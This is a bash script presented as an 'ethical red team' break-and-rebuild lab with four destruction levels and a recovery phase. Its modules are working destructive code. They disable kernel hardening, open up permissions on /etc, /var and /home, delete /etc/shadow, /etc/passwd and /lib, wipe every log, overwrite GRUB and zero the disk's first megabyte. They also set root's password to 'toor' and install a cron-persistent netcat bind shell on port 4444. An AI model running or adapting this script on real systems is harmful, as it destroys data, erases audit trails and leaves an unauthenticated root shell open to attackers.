#!/usr/bin/env bash
###############################################################################
# AGGRESSIVE DESTRUCTIVE TESTING & REBUILD LAB v2.0 – MAXIMUM REALISM EDITION
#
# Copyright © 2026 Devin (paidmecash). All Rights Reserved.
#
# DISCLAIMER:
#   This script is STRICTLY for ethical red teaming and destructive testing
#   on systems YOU personally own and are willing to completely wipe.
#   It will purposefully degrade security, stability, and performance.
#   **Use of this script may render the OS unbootable or permanently damaged.**
#   Full OS reinstall is highly probable after execution.
#
# ENHANCEMENTS OVER v1:
#   • Pre‑destruction backup (configs, binaries, bootloader)
#   • Four destruction levels (Light / Medium / Heavy / Maximum)
#   • Interactive mode with fine‑grained selection
#   • Comprehensive rebuild attempt (restore backup, reinstall packages,
#     reset permissions, repopulate critical files)
#   • Dry‑run mode (--simulate)
#   • Detailed logging with colorised output
#   • Better error handling and modular function design
###############################################################################

set -o pipefail
# We do NOT use -e because some commands are expected to fail

#======================= CONFIGURATION & GLOBALS ========================
COLOR_RESET='\033[0m'
COLOR_RED='\033[0;31m'
COLOR_GREEN='\033[0;32m'
COLOR_YELLOW='\033[1;33m'
COLOR_CYAN='\033[0;36m'
COLOR_MAGENTA='\033[0;35m'

LOG_DIR=""
BACKUP_DIR=""
TIMESTAMP=$(date +%Y%m%d-%H%M%S)
SCRIPT_NAME=$(basename "$0")
SIMULATE=false           # dry-run mode
RECOVERY_MODE=false      # only attempt recovery, no destruction

# Destruction level (1-4, default 3=Heavy)
DESTRUCTION_LEVEL=3

#======================= HELPER FUNCTIONS ========================
log() {
    local level="$1"; shift
    local msg="$*"
    local color="$COLOR_RESET"
    case "$level" in
        INFO)    color="$COLOR_GREEN" ;;
        WARN)    color="$COLOR_YELLOW" ;;
        ERR)     color="$COLOR_RED" ;;
        ACTION)  color="$COLOR_CYAN" ;;
        PHASE)   color="$COLOR_MAGENTA" ;;
    esac
    echo -e "[$(date '+%H:%M:%S')] ${color}[${level}]${COLOR_RESET} $msg" | tee -a "$LOG_DIR/main.log"
}

run_cmd() {
    local desc="$1"; shift
    if $SIMULATE; then
        log INFO "[SIMULATE] Would execute: $*"
    else
        log ACTION "$desc"
        if ! "$@" 2>>"$LOG_DIR/error.log"; then
            log WARN "Command failed: $* (see error.log)"
        fi
    fi
}

#======================= INITIALISATION ========================
setup_dirs() {
    mkdir -p "$LOG_DIR" "$BACKUP_DIR"
    log INFO "Logs: $LOG_DIR"
    log INFO "Backup: $BACKUP_DIR"
}

show_banner() {
    cat << "BANEOF"
╔══════════════════════════════════════════════════════════════════════════════╗
║   ██████╗ ██████╗ ███████╗ █████╗ ██╗  ██╗    ██╗    ██████╗ ███████╗██████╗ ██╗   ██╗██╗██╗     ██████╗   ║
║   ██╔══██╗██╔══██╗██╔════╝██╔══██╗██║ ██╔╝    ██║    ██╔══██╗██╔════╝██╔══██╗██║   ██║██║██║     ██╔══██╗  ║
║   ██████╔╝██████╔╝█████╗  ███████║█████╔╝     ██║    ██████╔╝█████╗  ██████╔╝██║   ██║██║██║     ██║  ██║  ║
║   ██╔══██╗██╔══██╗██╔══╝  ██╔══██║██╔═██╗     ██║    ██╔══██╗██╔══╝  ██║══██║██║   ██║██║██║     ██║  ██║  ║
║   ██████╔╝██║  ██║███████╗██║  ██║██║  ██╗    ██████╗██║  ██║███████╗██████╔╝╚██████╔╝██║███████╗██████╔╝  ║
║   ╚═════╝ ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝    ╚═════╝╚═╝  ╚═╝╚══════╝╚═════╝  ╚═════╝ ╚═╝╚══════╝╚═════╝   ║
║                                                                              ║
║                 BREAK & REBUILD LAB v2.0 – Ethical Red Team Tool             ║
║                     Copyright © 2026 Devin (paidmecash)                      ║
╚══════════════════════════════════════════════════════════════════════════════╝
BANEOF
}

confirm_execution() {
    echo -e "${COLOR_RED}┌──────────────────────────────────────────────────────────┐${COLOR_RESET}"
    echo -e "${COLOR_RED}│ WARNING: This script will purposefully degrade your OS.  │${COLOR_RESET}"
    echo -e "${COLOR_RED}│ Full OS reinstall is likely required.                    │${COLOR_RESET}"
    echo -e "${COLOR_RED}└──────────────────────────────────────────────────────────┘${COLOR_RESET}"
    read -rp "Type YES to proceed, NO to cancel: " confirm
    if [[ "$confirm" != "YES" ]]; then
        echo "Cancelled by user."
        exit 1
    fi
}

choose_destruction_level() {
    echo ""
    echo -e "${COLOR_CYAN}Choose destruction intensity:${COLOR_RESET}"
    echo "  1) Light   – Minor kernel tweaks, some file permission changes, stop a few services"
    echo "  2) Medium  – Corrupt configs, install vulnerable software, disable firewall"
    echo "  3) Heavy   – Above + delete critical system files, corrupt boot config, wipe logs"
    echo "  4) Maximum – Above + replace essential binaries with dummies, reset root password,"
    echo "               zero out MBR (risk of unbootable system)"
    read -rp "Enter level [1-4] (default 3): " level
    if [[ "$level" =~ ^[1-4]$ ]]; then
        DESTRUCTION_LEVEL=$level
    else
        DESTRUCTION_LEVEL=3
        log INFO "Using default level 3 (Heavy)"
    fi
    log INFO "Destruction level set to $DESTRUCTION_LEVEL"
}

#======================= BACKUP PHASE ========================
perform_backup() {
    log PHASE "Creating pre‑destruction snapshot..."
    local backup_archive="$BACKUP_DIR/backup_${TIMESTAMP}.tar.gz"

    # Critical files/directories to save
    local save_items=(
        /etc
        /boot
        /usr/sbin
        /usr/bin
        /bin
        /sbin
        /lib/systemd/system
        /etc/ssh
        /etc/sudoers
        /etc/sudoers.d
    )

    if ! $SIMULATE; then
        tar -czf "$backup_archive" "${save_items[@]}" 2>>"$LOG_DIR/error.log" && \
            log INFO "Backup saved to $backup_archive ($(du -h "$backup_archive" | cut -f1))"
    else
        log INFO "[SIMULATE] Would backup: ${save_items[*]} -> $backup_archive"
    fi
}

#======================= DESTRUCTION MODULES ========================
# Each module returns a description of what it did.

module_kernel_degrade() {
    local desc="Kernel security & performance degradation"
    log PHASE "Applying kernel degradation (ASLR, ptrace, swappiness)..."

    run_cmd "Disable ASLR"               sysctl -w kernel.randomize_va_space=0
    run_cmd "Disable kptr_restrict"      sysctl -w kernel.kptr_restrict=0
    run_cmd "Disable dmesg_restrict"     sysctl -w kernel.dmesg_restrict=0
    run_cmd "Allow ptrace by all"        sysctl -w kernel.yama.ptrace_scope=0
    run_cmd "Allow suid dumps"           sysctl -w fs.suid_dumpable=2
    run_cmd "Increase swappiness to 100" sysctl -w vm.swappiness=100
    run_cmd "Extend scheduling latency"  sysctl -w kernel.sched_latency_ns=100000000
    run_cmd "Lower TCP FIN timeout"      sysctl -w net.ipv4.tcp_fin_timeout=5

    # Make persistent (risky)
    if ! $SIMULATE; then
        cat <<EOF >> /etc/sysctl.conf
# === DESTRUCTIVE TWEAKS ADDED BY $SCRIPT_NAME ===
kernel.randomize_va_space=0
kernel.kptr_restrict=0
kernel.dmesg_restrict=0
kernel.yama.ptrace_scope=0
fs.suid_dumpable=2
vm.swappiness=100
kernel.sched_latency_ns=100000000
net.ipv4.tcp_fin_timeout=5
# ================================================
EOF
    fi
    echo "$desc"
}

module_filesystem_weaken() {
    local desc="Filesystem permission weakening & config corruption"
    log PHASE "Weakening file permissions and corrupting configs..."

    # Chmod 777 on critical directories
    run_cmd "Chmod 777 on /etc"      chmod -R 777 /etc
    run_cmd "Chmod 777 on /var"      chmod -R 777 /var
    run_cmd "Chmod 777 on /home"     chmod -R 777 /home
    run_cmd "Chmod 666 on conf files" find /etc -type f -name "*.conf" -exec chmod 666 {} +

    # Corrupt random conf files with junk
    if ! $SIMULATE; then
        while IFS= read -r file; do
            echo "# CORRUPTED BY $SCRIPT_NAME – $(date)" >> "$file"
            head -c 2048 /dev/urandom >> "$file"
        done < <(find /etc -type f \( -name "*.conf" -o -name "*.cfg" -o -name "sshd_config" \) | shuf | head -n 10)
    else
        log INFO "[SIMULATE] Would corrupt random config files"
    fi

    # Delete random configs
    if ! $SIMULATE; then
        find /etc -type f -name "*.conf" | shuf | head -n 5 | xargs -I {} rm -f {}
    else
        log INFO "[SIMULATE] Would delete random configs"
    fi
    echo "$desc"
}

module_stop_services() {
    local desc="Stopping and disabling critical services"
    log PHASE "Stopping services..."
    local svcs=(ssh apache2 nginx mysql mariadb ufw firewalld postgresql docker)
    for svc in "${svcs[@]}"; do
        run_cmd "Stop $svc"            systemctl stop "$svc"
        run_cmd "Disable $svc"         systemctl disable "$svc"
        run_cmd "Mask $svc"            systemctl mask "$svc" 2>/dev/null || true
    done
    echo "$desc"
}

module_firewall_disable() {
    local desc="Disabling firewall completely"
    log PHASE "Disabling firewall..."
    run_cmd "Flush iptables"         iptables -F
    run_cmd "Accept all iptables"    iptables -P INPUT ACCEPT
    run_cmd "Disable ufw"            ufw disable
    run_cmd "Stop firewalld"         systemctl stop firewalld
    echo "$desc"
}

module_install_vulnerable() {
    local desc="Installing outdated/vulnerable packages"
    if command -v apt-get >/dev/null 2>&1; then
        log PHASE "Installing vulnerable packages via apt-get..."
        run_cmd "Update package lists"             apt-get update -qq
        run_cmd "Install vsftpd"                   apt-get install -y -qq vsftpd
        run_cmd "Install telnetd"                  apt-get install -y -qq telnetd
        run_cmd "Install netcat"                   apt-get install -y -qq netcat-traditional
        if apt-cache show apache2=2.4.* >/dev/null 2>&1; then
            run_cmd "Install old Apache"           apt-get install -y -qq apache2=2.4.*
        fi
        run_cmd "Install php7.4 (if available)"     apt-get install -y -qq php7.4 2>/dev/null || true
    else
        log WARN "apt-get not found; skipping vulnerable package installation"
    fi
    echo "$desc"
}

module_wipe_logs() {
    local desc="Wiping system logs"
    log PHASE "Wiping all logs..."
    if ! $SIMULATE; then
        find /var/log -type f -exec sh -c 'echo "WIPED BY $SCRIPT_NAME $(date)" > "$1"' _ {} \;
        > /var/log/auth.log
        > /var/log/syslog
        > /var/log/messages
        echo "Logs wiped at $(date)" > "$LOG_DIR/log_wipe_note.txt"
    else
        log INFO "[SIMULATE] Would wipe logs"
    fi
    echo "$desc"
}

module_corrupt_bootloader() {
    local desc="Corrupting boot configuration (GRUB)"
    log PHASE "Corrupting GRUB config..."
    if [ -f /boot/grub/grub.cfg ]; then
        run_cmd "Overwrite grub.cfg with junk" dd if=/dev/urandom of=/boot/grub/grub.cfg bs=512 count=4
    fi
    echo "$desc"
}

module_break_binaries() {
    local desc="Replacing critical binaries with harmless dummies"
    log PHASE "Replacing essential binaries..."
    local critical_bins=(/bin/ls /bin/cp /bin/mv /usr/bin/sudo /usr/bin/ssh /usr/bin/scp /usr/bin/wget /usr/bin/curl)
    for bin in "${critical_bins[@]}"; do
        if [ -f "$bin" ]; then
            if ! $SIMULATE; then
                cp "$bin" "$BACKUP_DIR/$(basename "$bin")" 2>/dev/null || true
                echo "#!/bin/bash
echo \"*** BROKEN BY $SCRIPT_NAME ***\"
exit 127" > "$bin"
                chmod +x "$bin"
            else
                log INFO "[SIMULATE] Would replace $bin with a dummy"
            fi
        fi
    done
    echo "$desc"
}

module_fake_backdoor() {
    local desc="Simulating a backdoor (nc listener + cron persistence)"
    log PHASE "Deploying fake backdoor..."
    if ! $SIMULATE; then
        cat <<'FAKE' > /usr/local/bin/backdoor.sh
#!/bin/bash
echo "Backdoor activated - $(date)" >> /tmp/backdoor.log
(nc -lvp 4444 -e /bin/bash 2>/dev/null &)
FAKE
        chmod +x /usr/local/bin/backdoor.sh
        /usr/local/bin/backdoor.sh &
        # Add to root crontab
        (crontab -l 2>/dev/null; echo "@reboot /usr/local/bin/backdoor.sh") | crontab -
    else
        log INFO "[SIMULATE] Would create backdoor.sh and schedule via cron"
    fi
    echo "$desc"
}

module_zero_mbr() {
    local desc="Zeroing out the first sectors of the primary disk (!!)" 
    log PHASE "ZEROING MASTER BOOT RECORD – SYSTEM MAY BECOME UNBOOTABLE"
    # Detect primary disk (naïve: first non‑loop block device)
    local disk=$(lsblk -ndo NAME,TYPE | grep disk | head -1 | awk '{print $1}')
    if [ -n "$disk" ]; then
        run_cmd "Zero first 1MB of /dev/$disk" dd if=/dev/zero of="/dev/$disk" bs=512 count=2048
    else
        log ERR "Could not identify primary disk – skipping MBR zero"
    fi
    echo "$desc"
}

module_reset_root_password() {
    local desc="Resetting root password to a known value"
    log PHASE "Resetting root password to 'toor'..."
    if ! $SIMULATE; then
        echo "root:toor" | chpasswd 2>/dev/null || log WARN "chpasswd failed"
    else
        log INFO "[SIMULATE] Would set root password to 'toor'"
    fi
    echo "$desc"
}

#======================= LEVEL‑BASED DESTRUCTION ASSEMBLER ========================
run_destruction() {
    local level=$1

    log PHASE ">>> BEGIN DESTRUCTION (Level $level) <<<"

    case $level in
        1) # Light
            module_kernel_degrade
            module_filesystem_weaken
            module_stop_services
            ;;
        2) # Medium
            module_kernel_degrade
            module_filesystem_weaken
            module_stop_services
            module_firewall_disable
            module_install_vulnerable
            module_wipe_logs
            ;;
        3) # Heavy
            module_kernel_degrade
            module_filesystem_weaken
            module_stop_services
            module_firewall_disable
            module_install_vulnerable
            module_wipe_logs
            module_corrupt_bootloader
            # Also delete some critical system files
            run_cmd "Delete /etc/shadow"           rm -f /etc/shadow
            run_cmd "Delete /etc/passwd"           rm -f /etc/passwd
            run_cmd "Delete /etc/sudoers"          rm -f /etc/sudoers
            run_cmd "Delete /usr/bin/passwd"       rm -f /usr/bin/passwd
            module_fake_backdoor
            ;;
        4) # Maximum
            module_kernel_degrade
            module_filesystem_weaken
            module_stop_services
            module_firewall_disable
            module_install_vulnerable
            module_wipe_logs
            module_corrupt_bootloader
            module_break_binaries
            module_fake_backdoor
            module_zero_mbr
            module_reset_root_password
            # Extra mayhem
            run_cmd "Delete /lib"                  rm -rf /lib
            run_cmd "Unlink /bin/sh"               unlink /bin/sh 2>/dev/null || true
            ;;
    esac

    log PHASE ">>> DESTRUCTION COMPLETE <<<"
}

#======================= REBUILD / RECOVERY ATTEMPT ========================
run_rebuild() {
    log PHASE ">>> BEGIN REBUILD ATTEMPT <<<"

    # 1. Restore backup if available
    local backup_archive=$(ls -1t "$BACKUP_DIR"/backup_*.tar.gz 2>/dev/null | head -1)
    if [ -n "$backup_archive" ]; then
        log ACTION "Restoring from backup: $backup_archive"
        if ! $SIMULATE; then
            tar -xzf "$backup_archive" -C / 2>>"$LOG_DIR/error.log" || log ERR "Backup restore failed"
            log INFO "Backup restored successfully"
        else
            log INFO "[SIMULATE] Would restore backup to /"
        fi
    else
        log WARN "No backup found; attempting repair without snapshots"
    fi

    # 2. Reinstall essential packages
    if command -v apt-get >/dev/null 2>&1; then
        log ACTION "Reinstalling critical packages..."
        run_cmd "Fix broken installs"              apt-get install -f -y
        run_cmd "Reinstall coreutils"             apt-get install --reinstall -y coreutils
        run_cmd "Reinstall bash"                  apt-get install --reinstall -y bash
        run_cmd "Reinstall systemd"               apt-get install --reinstall -y systemd
        run_cmd "Reinstall openssh-server"        apt-get install --reinstall -y openssh-server
        run_cmd "Reinstall sudo"                  apt-get install --reinstall -y sudo
        run_cmd "Reinstall passwd"                apt-get install --reinstall -y passwd
        run_cmd "Reinstall grub-pc"               apt-get install --reinstall -y grub-pc
    fi

    # 3. Reset permission on critical directories
    run_cmd "Reset /etc permissions"       chmod 755 /etc
    run_cmd "Reset /var permissions"       chmod 755 /var
    run_cmd "Reset /home permissions"      chmod 755 /home
    run_cmd "Reset /boot permissions"      chmod 755 /boot

    # 4. Restore some basic configs from package defaults
    if command -v update-ca-certificates >/dev/null 2>&1; then
        run_cmd "Update CA certificates"   update-ca-certificates -f
    fi
    run_cmd "Regenerate SSH host keys"      ssh-keygen -A
    run_cmd "Update GRUB"                   update-grub

    # 5. Restart essential services
    for svc in ssh systemd-journald networking; do
        run_cmd "Restart $svc" systemctl restart "$svc"
        run_cmd "Enable $svc" systemctl enable "$svc"
    done

    # 6. Restore default iptables rules (empty)
    run_cmd "Reset iptables to default" iptables -P INPUT ACCEPT; iptables -P FORWARD ACCEPT; iptables -P OUTPUT ACCEPT; iptables -F

    log PHASE ">>> REBUILD ATTEMPT FINISHED – STABILITY NOT GUARANTEED <<<"
}

#======================= FINAL SUMMARY ========================
summary() {
    echo ""
    echo -e "${COLOR_RED}==================================================================${COLOR_RESET}"
    echo -e "${COLOR_RED}  DESTRUCTION CYCLE FINISHED (Level $DESTRUCTION_LEVEL)${COLOR_RESET}"
    echo -e "${COLOR_RED}  Copyright © 2026 Devin (paidmecash). All Rights Reserved.${COLOR_RESET}"
    echo -e "${COLOR_RED}==================================================================${COLOR_RESET}"
    echo "Logs: $LOG_DIR"
    echo "Backup (if any): $(ls -1t "$BACKUP_DIR"/backup_*.tar.gz 2>/dev/null | head -1 || echo 'none')"
    echo ""
    echo -e "${COLOR_YELLOW}This system has been heavily compromised.${COLOR_RESET}"
    echo -e "${COLOR_YELLOW}Many components may be unrecoverable. Full OS reinstall is strongly advised.${COLOR_RESET}"
    echo -e "${COLOR_YELLOW}Use the backup to partially restore, but do not trust its integrity.${COLOR_RESET}"
}

#======================= COMMAND LINE PARSING ========================
usage() {
    cat <<USAGE
Usage: $SCRIPT_NAME [options]

Options:
  --level <1-4>      Set destruction intensity (default 3)
  --recover          Run rebuild phase only (skip destruction)
  --simulate         Dry-run: show what would be done without altering system
  --help             Show this help

Examples:
  $SCRIPT_NAME                     # Interactive mode
  $SCRIPT_NAME --level 4            # Maximum destruction directly
  $SCRIPT_NAME --simulate --level 2 # Preview a medium run
USAGE
    exit 0
}

parse_args() {
    while [[ $# -gt 0 ]]; do
        case "$1" in
            --level)
                if [[ "$2" =~ ^[1-4]$ ]]; then
                    DESTRUCTION_LEVEL=$2
                    shift 2
                else
                    echo "Invalid level. Use 1-4."
                    exit 1
                fi
                ;;
            --recover)
                RECOVERY_MODE=true
                shift
                ;;
            --simulate)
                SIMULATE=true
                shift
                ;;
            --help)
                usage
                ;;
            *)
                echo "Unknown option: $1"
                usage
                ;;
        esac
    done
}

#======================= MAIN ========================
main() {
    parse_args "$@"

    # Basic env setup
    LOG_DIR="./destruction-logs-$TIMESTAMP"
    BACKUP_DIR="$LOG_DIR/backup"
    setup_dirs

    show_banner

    if $SIMULATE; then
        echo -e "${COLOR_YELLOW}>>> DRY-RUN MODE: No real changes will be made <<<${COLOR_RESET}"
    fi

    if ! $RECOVERY_MODE; then
        # If not in recovery mode, ask confirmation and maybe level
        if [[ $# -eq 0 || "$DESTRUCTION_LEVEL" == "3" ]]; then
            # Interactive – let user pick level and confirm
            confirm_execution
            choose_destruction_level
        else
            # Non-interactive (level passed on command line) – just confirm
            confirm_execution
        fi

        # Step 1: Backup
        perform_backup

        # Step 2: Destruction
        run_destruction "$DESTRUCTION_LEVEL"
    else
        log INFO "Recovery mode – skipping destruction"
    fi

    # Step 3: Rebuild attempt (always runs, even after destruction)
    run_rebuild

    # Step 4: Summary
    summary

    log INFO "Script completed."
}

main "$@"